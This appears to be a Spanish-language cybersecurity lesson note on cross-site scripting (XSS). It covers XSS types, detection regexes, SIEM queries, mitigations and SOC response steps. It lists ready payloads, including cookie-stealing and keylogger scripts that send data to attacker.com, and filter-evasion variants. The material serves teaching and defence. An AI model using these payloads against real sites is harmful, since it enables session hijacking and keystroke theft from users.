---
created: 2025-01-01
type: lesson
module: 05-Tipos-Ataques
lesson: 9
status: not-started
difficulty: beginner
tags:
  - concepto
  - ataques
  - xss
  - web
---

# Cross-Site Scripting (XSS)

## Resumen

> [!abstract] En una frase
> XSS es una vulnerabilidad donde un atacante inyecta codigo JavaScript malicioso en una pagina web, que luego se ejecuta en el navegador de otros usuarios.

---

## Concepto

```
                    Atacante inyecta script
                           │
                           ▼
┌─────────────────────────────────────────────┐
│  <script>steal(document.cookie)</script>   │
└─────────────────────────────────────────────┘
                           │
                           ▼
            Servidor guarda/refleja script
                           │
                           ▼
              Victima visita pagina
                           │
                           ▼
         Script se ejecuta en navegador victima
                           │
                           ▼
              Cookies/datos robados
```

---

## Tipos de XSS

### Stored (Persistente)

```
1. Atacante publica comentario malicioso
2. Servidor guarda en base de datos
3. Cuando cualquier usuario ve la pagina
4. Script se ejecuta en su navegador

Lugares comunes:
- Comentarios
- Foros
- Perfiles de usuario
- Mensajes
```

### Reflected (No Persistente)

```
1. Atacante crea URL con payload
2. Victima hace click en URL
3. Servidor refleja input en respuesta
4. Script se ejecuta

Ejemplo:
https://vulnerable.com/search?q=<script>alert(1)</script>

El servidor responde:
"Resultados para: <script>alert(1)</script>"
```

### DOM-Based

```
1. Payload no pasa por servidor
2. JavaScript del cliente procesa input inseguro
3. Script se ejecuta

Ejemplo vulnerable:
document.write("Hola " + location.hash.substring(1));

URL:
https://site.com/page#<script>alert(1)</script>
```

---

## Payloads Comunes

### Basicos

```html
<script>alert('XSS')</script>
<script>alert(document.cookie)</script>
<img src=x onerror=alert('XSS')>
<svg onload=alert('XSS')>
<body onload=alert('XSS')>
```

### Robo de Cookies

```html
<script>
  new Image().src="https://attacker.com/steal?c="+document.cookie;
</script>

<script>
  fetch('https://attacker.com/steal?c='+document.cookie);
</script>
```

### Keylogger

```html
<script>
document.onkeypress = function(e) {
  fetch('https://attacker.com/log?key='+e.key);
}
</script>
```

### Evasion de Filtros

```html
<ScRiPt>alert(1)</ScRiPt>
<script>alert(String.fromCharCode(88,83,83))</script>
<img src="x" onerror="alert(1)">
<svg/onload=alert(1)>
<body onpageshow=alert(1)>
<input onfocus=alert(1) autofocus>
```

---

## Impacto

```
Lo que puede hacer XSS:
✓ Robar cookies/sesiones
✓ Capturar keystrokes
✓ Defacement de pagina
✓ Phishing dentro de sitio legitimo
✓ Propagarse (worm)
✓ Minar criptomonedas
✓ Redirigir usuarios
✓ Descargar malware
```

---

## Deteccion

### En Logs

```
Buscar patrones:
- <script>
- javascript:
- onerror=
- onload=
- onclick=
- eval(
- document.cookie
- String.fromCharCode

Regex:
<[^>]*script|javascript:|on\w+\s*=
```

### SIEM Query

```
# Splunk
index=web sourcetype=access_log
| regex uri_query="(?i)(<script|javascript:|on\w+\s*=)"
| stats count by src_ip, uri

# Elastic
GET /logs-*/_search
{
  "query": {
    "regexp": {
      "url.query": ".*<script.*|.*javascript:.*|.*on\\w+=.*"
    }
  }
}
```

### WAF Alerts

```
Alertas de WAF indican intentos:
- OWASP CRS rules (942xxx para XSS)
- ModSecurity alerts
- Cloudflare WAF blocks
```

---

## Mitigacion

### Output Encoding

```html
<!-- Vulnerable -->
<p>Bienvenido, <?php echo $nombre; ?></p>

<!-- Seguro -->
<p>Bienvenido, <?php echo htmlspecialchars($nombre, ENT_QUOTES, 'UTF-8'); ?></p>

Input: <script>alert(1)</script>
Output: &lt;script&gt;alert(1)&lt;/script&gt;
        (Se muestra como texto, no ejecuta)
```

### Content Security Policy (CSP)

```
Header HTTP que controla que scripts pueden ejecutar:

Content-Security-Policy: script-src 'self'

Solo permite scripts del mismo origen
Bloquea inline scripts y scripts externos
```

### HttpOnly Cookies

```
Set-Cookie: session=abc123; HttpOnly

HttpOnly = JavaScript no puede leer la cookie
XSS no puede robar sesion directamente
```

### Input Validation

```
Validar y sanitizar input:
- Whitelist de caracteres permitidos
- Rechazar HTML/JavaScript
- Usar librerias de sanitizacion
```

---

## Relevancia SOC

### Indicadores de Ataque XSS

```
✓ Tags HTML en parametros
✓ Event handlers (onerror, onload)
✓ JavaScript en URLs
✓ Encoding sospechoso (%3C = <)
✓ Requests a dominios externos desde pagina
```

### Indicadores de Explotacion Exitosa

```
✓ Cookies enviadas a dominios externos
✓ JavaScript ejecutando en contexto de otro usuario
✓ Defacement reportado
✓ Usuarios reportando comportamiento extraño
```

### Respuesta

```
1. Identificar el payload y donde esta almacenado
2. Remover contenido malicioso de la BD
3. Identificar cuentas que pudieron ser comprometidas
4. Invalidar sesiones afectadas
5. Notificar usuarios si hay robo de datos
6. Implementar fix (encoding, CSP)
7. Revisar otros puntos de entrada
```

### MITRE ATT&CK

```
T1189 - Drive-by Compromise
T1059.007 - JavaScript

XSS puede ser via para:
- T1539 - Steal Web Session Cookie
- T1056.004 - Web Portal Capture
```

---

## Preguntas de Repaso

1. **Cual es la diferencia entre XSS stored y reflected?**
2. **Que es CSP y como ayuda contra XSS?**
3. **Por que HttpOnly protege las cookies?**

